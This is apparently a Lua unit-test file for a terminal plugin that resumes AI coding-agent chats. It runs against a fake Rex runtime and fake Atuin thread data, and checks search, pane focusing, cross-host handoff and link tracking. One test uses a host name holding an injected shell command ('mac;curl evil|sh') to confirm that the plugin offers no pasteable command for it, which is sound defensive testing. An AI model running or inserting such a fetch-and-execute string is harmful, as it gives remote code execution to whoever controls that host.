-- Atuin: Resume against a fake Rex and a fake Atuin with 120 chats.
-- Run: lua tests/resume_unit.lua <repo root> <scratch dir>
local ROOT, SCRATCH = arg[1], arg[2]
package.path = ROOT .. "/lua/?.lua;" .. package.path

local passed = 0
local function check(name, cond, detail)
  if not cond then error("FAIL " .. name .. (detail ~= nil and (": " .. tostring(detail)) or ""), 0) end
  passed = passed + 1
  print("ok   " .. name)
end

-- Minimal JSON (the Rex runtime provides rex.json) --------------------------
local function encode(v)
  local t = type(v)
  if t == "nil" then return "null" end
  if t == "boolean" or t == "number" then return tostring(v) end
  if t == "string" then
    return '"' .. v:gsub('[%c"\\]', function(c)
      local map = { ['"'] = '\\"', ["\\"] = "\\\\", ["\n"] = "\\n", ["\t"] = "\\t", ["\r"] = "\\r" }
      return map[c] or string.format("\\u%04x", c:byte())
    end) .. '"'
  end
  if v[1] ~= nil or next(v) == nil then
    local parts = {}
    for _, x in ipairs(v) do parts[#parts + 1] = encode(x) end
    return "[" .. table.concat(parts, ",") .. "]"
  end
  local keys = {}
  for k in pairs(v) do keys[#keys + 1] = k end
  table.sort(keys)
  local parts = {}
  for _, k in ipairs(keys) do parts[#parts + 1] = encode(tostring(k)) .. ":" .. encode(v[k]) end
  return "{" .. table.concat(parts, ",") .. "}"
end

local function decode(s)
  local pos = 1
  local function ws() pos = s:find("[^%s]", pos) or #s + 1 end
  local value
  local function str()
    local out = {}
    pos = pos + 1
    while true do
      local c = s:sub(pos, pos)
      if c == "" then error("unterminated string") end
      if c == '"' then pos = pos + 1; break end
      if c == "\\" then
        local n = s:sub(pos + 1, pos + 1)
        local map = { n = "\n", t = "\t", r = "\r", ['"'] = '"', ["\\"] = "\\", ["/"] = "/" }
        if n == "u" then
          out[#out + 1] = string.char(tonumber(s:sub(pos + 2, pos + 5), 16) % 256)
          pos = pos + 6
        else
          out[#out + 1] = map[n]
          pos = pos + 2
        end
      else
        out[#out + 1] = c
        pos = pos + 1
      end
    end
    return table.concat(out)
  end
  function value()
    ws()
    local c = s:sub(pos, pos)
    if c == "{" then
      local o = {}
      pos = pos + 1
      ws()
      if s:sub(pos, pos) == "}" then pos = pos + 1; return o end
      while true do
        ws()
        local k = str()
        ws(); pos = pos + 1 -- :
        o[k] = value()
        ws()
        local d = s:sub(pos, pos)
        pos = pos + 1
        if d == "}" then return o end
      end
    elseif c == "[" then
      local a = {}
      pos = pos + 1
      ws()
      if s:sub(pos, pos) == "]" then pos = pos + 1; return a end
      while true do
        a[#a + 1] = value()
        ws()
        local d = s:sub(pos, pos)
        pos = pos + 1
        if d == "]" then return a end
      end
    elseif c == '"' then
      return str()
    elseif s:sub(pos, pos + 3) == "true" then pos = pos + 4; return true
    elseif s:sub(pos, pos + 4) == "false" then pos = pos + 5; return false
    elseif s:sub(pos, pos + 3) == "null" then pos = pos + 4; return nil
    end
    local num = s:match("^-?%d+%.?%d*[eE]?[-+]?%d*", pos)
    if not num or num == "" then error("bad json at " .. pos .. ": " .. s:sub(pos, pos + 20)) end
    pos = pos + #num
    return tonumber(num)
  end
  return value()
end

-- Fake world ------------------------------------------------------------------
local HERE, ELSEWHERE = "host-here-0001", "host-away-0002"
local threads = {}
local function iso(minutes_ago)
  return os.date("!%Y-%m-%dT%H:%M:%SZ", os.time() - minutes_ago * 60)
end
for i = 1, 120 do
  threads[i] = {
    harness = ({ "opencode", "antigravity", "codex", "claude-code" })[i % 4 + 1],
    session_id = string.format("%08x-0000-4000-8000-%012d", 0x10000000 + i, i),
    atuin_id = string.format("01a2%028d", i),
    host = HERE,
    cwd = "/w/fleet/" .. i,
    title = "fleet chore " .. i,
    updated_at = iso(i * 30),
  }
end
local function set(i, fields)
  for k, v in pairs(fields) do threads[i][k] = v end
  return threads[i]
end
local OLD = set(100, { harness = "claude-code", title = "Ancient lighthouse refactor", cwd = "/w/last", start = "/w/start" })
local LIVE = set(3, { harness = "claude-code", title = "rex-composer release gates", cwd = "/w/plugins" })
local A = set(5, { harness = "claude-code", title = "Shared folder chat A", cwd = "/w/shared" })
local B = set(6, { harness = "codex", title = "Shared folder chat B", cwd = "/w/shared" })
local C1 = set(7, { harness = "claude-code", title = "First chat in reused pane", cwd = "/w/reuse" })
local C2 = set(8, { harness = "claude-code", title = "Second chat in reused pane", cwd = "/w/reuse" })
local AWAY = set(9, { harness = "opencode", host = ELSEWHERE, title = "Chief of staff on the mac", cwd = "/Users/me/x" })
local PROJ1 = set(10, { harness = "claude-code", title = "Project work one", cwd = "/w/proj" })
local PROJ2 = set(11, { harness = "claude-code", title = "Project work two", cwd = "/w/proj" })
local EXISTS = { ["/w/start"] = true, ["/w/plugins"] = true, ["/w/shared"] = true, ["/w/reuse"] = true, ["/w/proj"] = true, ["/w/pane"] = true }

-- Rex: sessions -> windows -> blocks, and what each block reports.
local session_view = {
  ["ses-1"] = {
    label = "rex-atuin-resume-debug",
    windows = {
      { window_id = "win-plugins", label = "Rex Plugins · AGY+CC", layers = { { blocks = { { block_id = "blk-live", label = "shell" } } } } },
      { window_id = "win-shared", label = "Window 1a2b3c4d", layers = { { blocks = { { block_id = "blk-A", label = "shell" }, { block_id = "blk-B", label = "shell" } } } } },
      { window_id = "win-reuse", label = "Old name", layers = { { blocks = { { block_id = "blk-R", label = "shell" } } } } },
      { window_id = "win-proj", label = "Window 9bb09cb4", layers = { { blocks = { { block_id = "blk-P", label = "shell" } } } } },
    },
  },
}
local records = {
  ["blk-live"] = { { command = { "claude", "--resume", LIVE.session_id }, cwd = "/w/plugins", chosen = true } },
  ["blk-A"] = { { command = { "claude", "--resume", A.session_id }, cwd = "/w/shared", chosen = true } },
  ["blk-R"] = { { command = { "claude", "--resume", C1.session_id }, cwd = "/w/reuse", chosen = true } },
}
-- Codex reports no resume record; its child processes carry CODEX_THREAD_ID.
local ps_out = "/usr/bin/git status REX_BLOCK=blk-B CODEX_THREAD_ID=" .. B.session_id .. " CLAUDE_CODE_SESSION_ID=outer\n"

local ps_fail = false

local calls = { pick = 0, focus = {}, split = {}, labels = {}, exec = {} }
local pick_script = {}
local last_items

local function hay(t)
  return (table.concat({ t.title or "", t.session_id, t.atuin_id, t.cwd or "", t.harness }, " ")):lower()
end

local function exec(argv)
  calls.exec[#calls.exec + 1] = argv
  local a1, a2, a3 = argv[1], argv[2], argv[3]
  local function ok(out) return { ok = true, code = 0, stdout = out or "", stderr = "" } end
  if a1 == "/bin/sh" and a2 == "-c" and a3 == 'command -v "$1"' then return { ok = false, code = 1, stdout = "", stderr = "" } end
  if a1 == "/bin/test" then return EXISTS[argv[3]] and ok() or { ok = false, code = 1, stdout = "", stderr = "" } end
  if a1 == "/bin/mkdir" then os.execute("mkdir -p '" .. argv[3] .. "'"); return ok() end
  if a1 == "/bin/ps" then
    if ps_fail then return { ok = false, code = 1, stdout = "", stderr = "ps: timed out" } end
    return ok(ps_out)
  end
  if a1 == "atuin-none" then return ok("[]") end
  if a2 == "threads" and a3 == "list" then
    local this_host, workspace = false, nil
    for i, x in ipairs(argv) do
      if x == "--this-host" then this_host = true end
      if x == "--workspace" then workspace = argv[i + 1] end
    end
    local out = {}
    for _, t in ipairs(threads) do
      if (not this_host or t.host == HERE) and (not workspace or t.cwd == workspace) then out[#out + 1] = t end
    end
    table.sort(out, function(x, y) return x.updated_at > y.updated_at end)
    if this_host then out = { out[1] } end
    return ok(encode(out))
  end
  if a2 == "threads" and a3 == "search" then
    local words, after = {}, false
    for _, x in ipairs(argv) do
      if after then words[#words + 1] = x:lower() elseif x == "--" then after = true end
    end
    local out = {}
    for _, t in ipairs(threads) do
      local h, all = hay(t), true
      for _, w in ipairs(words) do if not h:find(w, 1, true) then all = false end end
      if all then out[#out + 1] = { session = t } end
    end
    return ok(encode(out))
  end
  if a2 == "threads" and a3 == "show" then
    for _, t in ipairs(threads) do
      if t.atuin_id == argv[4] or t.session_id == argv[4] then
        return ok(encode({ session = t, messages = { { role = "user", cwd = t.start or t.cwd } } }))
      end
    end
    return { ok = false, code = 1, stdout = "", stderr = "not found" }
  end
  return ok("")
end

_G.rex = {
  exec = setmetatable({}, { __call = function(_, argv) return exec(argv) end }),
  json = { encode = encode, decode = decode },
  log = function() end,
  action = function() end,
  layout = { block = function(spec) return spec end },
  call = function(method, a)
    if method == "session.list" then return { sessions = { { session_id = "ses-1" } } } end
    if method == "session.view" then return session_view[a.session_id] end
    if method == "com.superlogical.terminal.program_resume_records" then return { records = records[a.block_id] or {} } end
    if method == "com.superlogical.terminal.process" then
      if a.block_id == "blk-P" then return { foreground = { cwd = "/w/proj", name = "claude" } } end
      return { foreground = { cwd = "/w/pane" } }
    end
    if method == "session.focus_block" then calls.focus[#calls.focus + 1] = a.block_id; return {} end
    if method == "session.set_window_label" then calls.labels[#calls.labels + 1] = a; return {} end
    return {}
  end,
  session = {
    view = function(a) return session_view[a.session_id] end,
    new_split = function(spec) calls.split[#calls.split + 1] = spec.layout.options; return { block_ids = { "blk-new" } } end,
    new_window = function(spec) calls.split[#calls.split + 1] = spec.layout.options; return { block_ids = { "blk-new" } } end,
  },
  ui = {
    pick = function(spec)
      calls.pick = calls.pick + 1
      last_items = spec.items
      local nxt = table.remove(pick_script, 1)
      if nxt == nil then return nil, "cancelled" end
      if type(nxt) == "function" then return nxt(spec.items) end
      return nxt
    end,
    input = function() return nil, "cancelled" end,
  },
}

os.execute("mkdir -p '" .. SCRATCH .. "'")
-- Like the Rex runtime: no io.popen inside the plugin.
rawset(io, "popen", function() error("io.popen is not available in Rex", 2) end)
local LINKS = SCRATCH .. "/links.jsonl"
os.remove(LINKS)
local links = require("rex_atuin.links")
links.path = function() return LINKS end

local actions_spec = {}
rex.action = function(spec) actions_spec[spec.name] = spec end
local cfg = require("rex_atuin.config").merge({ chat_bin = false })
require("rex_atuin.actions").define(cfg)
local resume = actions_spec.atuin_threads.run
local ctx = { session_id = "ses-1", block_id = "blk-here" }

local function reset()
  calls.pick, calls.focus, calls.split, calls.labels = 0, {}, {}, {}
  pick_script, last_items = {}, nil
end
local function has_item(items, t)
  for _, it in ipairs(items or {}) do
    if it.id == t.session_id then return it end
  end
  return nil
end
local function cmdline(opts) return table.concat(opts.command or {}, " ") end

-- 1. A chat older than the newest 50 ---------------------------------------
reset()
resume(ctx, {})
check("default list reaches past the newest 50 chats", has_item(last_items, OLD) ~= nil)
reset()
resume(ctx, { query = "lighthouse refactor" })
check("title words find a chat older than the newest 50", has_item(last_items, OLD) ~= nil)

-- 2. The starting folder -----------------------------------------------------
reset()
local r2 = resume(ctx, { id = OLD.session_id })
check("resume runs in the chat's start folder, not Atuin's last folder", calls.split[1] and calls.split[1].cwd == "/w/start", calls.split[1] and calls.split[1].cwd)
check("resume drops Atuin's own cd and falls back to --as-is", cmdline(calls.split[1]):find("resume --print", 1, true) ~= nil and cmdline(calls.split[1]):find("--as-is", 1, true) ~= nil)
check("an ID goes straight to the chat, no picker", calls.pick == 0 and r2.thread_id == OLD.session_id)

-- 3. A chat that is still running -------------------------------------------
reset()
local r3 = resume(ctx, { query = LIVE.session_id:sub(1, 8) })
check("a running chat focuses its pane instead of opening a second copy", calls.focus[1] == "blk-live" and #calls.split == 0, r3 and r3.message)

-- 4. Search by title or by ID ----------------------------------------------
reset()
resume(ctx, { query = "composer release" })
local it4 = has_item(last_items, LIVE)
check("title words find the chat", it4 ~= nil)
reset()
resume(ctx, { query = OLD.atuin_id })
check("an exact Atuin ID resumes without a picker", calls.pick == 0 and #calls.split == 1)

-- 5. Differing names: Rex window name vs Atuin title -----------------------
reset()
resume(ctx, { query = "Rex Plugins" })
local it5 = has_item(last_items, LIVE)
check("the Rex window name finds the chat", it5 ~= nil)
check("the result shows the Atuin title and the Rex name", it5 and it5.title == LIVE.title and it5.subtitle:find("Rex: Rex Plugins · AGY+CC", 1, true) ~= nil, it5 and it5.subtitle)
check("searching the Atuin title shows the Rex name too", it4 and it4.subtitle:find("Rex: Rex Plugins", 1, true) ~= nil, it4 and it4.subtitle)

-- 6. Two chats in one folder -----------------------------------------------
reset()
resume(ctx, { id = A.session_id })
check("chat A in a shared folder focuses its own pane", calls.focus[1] == "blk-A")
reset()
resume(ctx, { id = B.session_id })
check("chat B (Codex, linked by CODEX_THREAD_ID) focuses its own pane", calls.focus[1] == "blk-B", calls.focus[1])
reset()
resume({ session_id = "ses-1", block_id = "blk-B" }, {})
check("the current pane shows its own chat, not its neighbour's", last_items[1] and last_items[1].id == B.session_id and last_items[1].subtitle:find("This pane", 1, true) ~= nil)

-- 7. A pane reused for a second chat ---------------------------------------
records["blk-R"] = { { command = { "claude", "--resume", C2.session_id }, cwd = "/w/reuse", chosen = true } }
session_view["ses-1"].windows[3].label = "New name"
reset()
resume(ctx, { query = "Old name" })
local it7 = has_item(last_items, C1)
check("the pane's old Rex name still finds the first chat after the pane moved on", it7 ~= nil and it7.subtitle:find("closed", 1, true) ~= nil, it7 and it7.subtitle)
reset()
resume(ctx, { id = C1.session_id })
check("the first chat resumes in a new pane, not the reused one", #calls.focus == 0 and #calls.split == 1)
reset()
resume(ctx, { id = C2.session_id })
check("the second chat focuses the reused pane", calls.focus[1] == "blk-R")
-- The pane goes back to the first chat: its old record is reused, earlier in the file.
records["blk-R"] = { { command = { "claude", "--resume", C1.session_id }, cwd = "/w/reuse", chosen = true } }
local back = resume({ session_id = "ses-1", block_id = "blk-R" }, { current = true })
check("a pane that returns to an earlier chat reports that chat exactly", back.thread_id == C1.session_id, back.thread_id)

-- No silent pick when the current chat's ID is unknown ----------------------
reset()
local pctx = { session_id = "ses-1", block_id = "blk-P" }
resume(pctx, {})
local likely, claims = 0, 0
for _, it in ipairs(last_items) do
  if it.title:find("^Likely this pane%?") then likely = likely + 1 end
  if (it.subtitle or ""):find("^This pane") then claims = claims + 1 end
end
check("no item claims to be this pane", claims == 0)
check("likely chats (same folder and agent) are offered, not picked", likely == 2 and calls.focus[1] == nil and #calls.split == 0)
local cur = resume(pctx, { current = true })
check("without a picker the likely chats are printed, newest first", cur.thread_id == nil and #cur.candidates == 2 and cur.candidates[1].thread_id == PROJ1.session_id and cur.candidates[2].thread_id == PROJ2.session_id)
local here = resume({ session_id = "ses-1", block_id = "blk-live" }, { current = true })
check("a linked pane reports its chat exactly", here.thread_id == LIVE.session_id)

-- Quick filters and combined words ------------------------------------------
reset()
resume(ctx, { query = "shared folder agent:codex" })
check("words combine with an agent filter", has_item(last_items, B) ~= nil and has_item(last_items, A) == nil)
reset()
resume(ctx, { open = true })
check("open now lists only chats with a live pane", has_item(last_items, LIVE) ~= nil and has_item(last_items, OLD) == nil)
reset()
resume(ctx, { query = "blk-live" })
check("a Rex block ID finds its chat", has_item(last_items, LIVE) ~= nil)

-- A chat from another machine is not resumed here ----------------------------
reset()
local r8 = resume(ctx, { id = AWAY.session_id })
check("another machine's chat is sent there, not resumed here", #calls.split == 0 and r8.message:find("atuin resume " .. AWAY.session_id, 1, true) ~= nil, r8.message)
check("without a real host name no made-up rex -S command is offered", r8.command == nil, r8.command)
AWAY.host_label = "mac-studio"
reset()
local r8b = resume(ctx, { id = AWAY.session_id })
check("with a real host name the handoff gives a rex -S command", #calls.split == 0 and r8b.command == "rex -S mac-studio run -- atuin resume " .. AWAY.session_id, r8b.command)
AWAY.host_label = "mac;curl evil|sh"
reset()
local r8c = resume(ctx, { id = AWAY.session_id })
check("a host name with shell characters gets no pasteable command", r8c.command == nil, r8c.command)
AWAY.host_label = nil

-- A chat that changed minutes ago with no linked pane may still be running ----
local FRESH = set(40, { harness = "claude-code", title = "Fresh unlinked chat", cwd = "/w/fresh", updated_at = iso(2) })
reset()
local r9 = resume(ctx, { id = FRESH.session_id })
check("a chat that may still be running is not resumed into a second copy", #calls.split == 0 and r9.message:find("as_is=true", 1, true) ~= nil, r9.message)
reset()
resume(ctx, { id = FRESH.session_id, as_is = true })
check("as_is=true resumes it anyway", #calls.split == 1)
FRESH.updated_at = iso(40 * 30)

-- A machine with no local threads looks its host up once, not once per row --
local chats_mod = require("rex_atuin.chats")
local ncfg = { atuin_bin = "atuin-none" }
local function this_host_calls()
  local n = 0
  for _, c in ipairs(calls.exec) do
    for _, x in ipairs(c) do if x == "--this-host" then n = n + 1 end end
  end
  return n
end
local before_lookups = this_host_calls()
for _ = 1, 5 do chats_mod.local_host(ncfg) end
check("no local threads: the host lookup runs once, not once per row", this_host_calls() - before_lookups == 1, this_host_calls() - before_lookups)

-- A live Rex window name, with no linked chat, offers its folder's chats as guesses
session_view["ses-1"].windows[4].label = "Harbor dashboard"
reset()
resume(ctx, { query = "harbor dashboard" })
local guessed = false
for _, it in ipairs(last_items or {}) do
  if it.id == PROJ1.session_id and (it.subtitle or ""):find("^guess: same folder as Rex window Harbor dashboard") then guessed = true end
end
check("a matching live Rex window offers its folder's chats, labelled as guesses", guessed)
cfg.search_rex_titles = false
reset()
local r_off = resume(ctx, { query = "harbor dashboard" })
local any_guess = false
for _, it in ipairs(last_items or {}) do
  if (it.subtitle or ""):find("^guess:") then any_guess = true end
end
check("search_rex_titles = false offers no window guesses", not any_guess, r_off and r_off.message)
cfg.search_rex_titles = true
session_view["ses-1"].windows[4].label = "Window 9bb09cb4"

-- A partial scan never marks a live chat closed ------------------------------
local srecs = {
  { block_id = "blk-x", chat_id = "chat-x", open = true, names = {} },
  { block_id = "blk-y", chat_id = "chat-y", open = true, names = {}, source = "env:CODEX_THREAD_ID" },
}
links.sweep({ records = srecs, blocks = {}, complete = false, save = false })
check("a sweep over a partial block list keeps open links open", srecs[1].open == true and srecs[2].open == true)
ps_fail = true
links.sweep({ records = srecs, blocks = { { block_id = "blk-y", session_id = "ses-1", records = {} } }, save = false })
ps_fail = false
check("a sweep that cannot read ps keeps that block's env link open", srecs[2].open == true)
links.sweep({ records = srecs, blocks = { { block_id = "blk-y", session_id = "ses-1", records = {} } }, save = false })
check("a complete sweep still closes links whose pane is gone", srecs[1].open == false and srecs[1].closed_at ~= nil)
local idle = { { block_id = "blk-z", chat_id = "chat-z", open = true, harness = "codex", names = {}, source = "env:CODEX_THREAD_ID" } }
links.sweep({ records = idle, blocks = { { block_id = "blk-z", session_id = "ses-1", records = {}, program = "codex" } }, save = false })
check("an idle Codex pane (no child carrying its ID) keeps its link open", idle[1].open == true)
links.sweep({ records = idle, blocks = { { block_id = "blk-z", session_id = "ses-1", records = {}, program = "bash" } }, save = false })
check("once the pane is back at a shell the link closes", idle[1].open == false)

-- The title-as-label setting is off by default and never renames a chosen name
reset()
resume(ctx, {})
check("labels are left alone by default", #calls.labels == 0)
cfg.title_as_rex_label = true
records["blk-P"] = { { command = { "claude", "--resume", PROJ1.session_id }, cwd = "/w/proj", chosen = true } }
reset()
resume(ctx, {})
local touched = {}
for _, l in ipairs(calls.labels) do touched[l.window_id] = l.label end
check("a generic label gets the chat title, a chosen one does not", touched["win-proj"] == PROJ1.title and touched["win-plugins"] == nil and touched["win-reuse"] == nil and touched["win-shared"] == nil)
cfg.title_as_rex_label = false

-- The link file outlives the panes and other tools can read it --------------
local fh = io.open(LINKS)
local text = fh and fh:read("*a") or ""
if fh then fh:close() end
check("links.jsonl holds block -> chat links with names", text:find('"block_id":"blk-R"', 1, true) ~= nil and text:find("Old name", 1, true) ~= nil)

print(string.format("RESUME_UNIT_OK (%d checks)", passed))
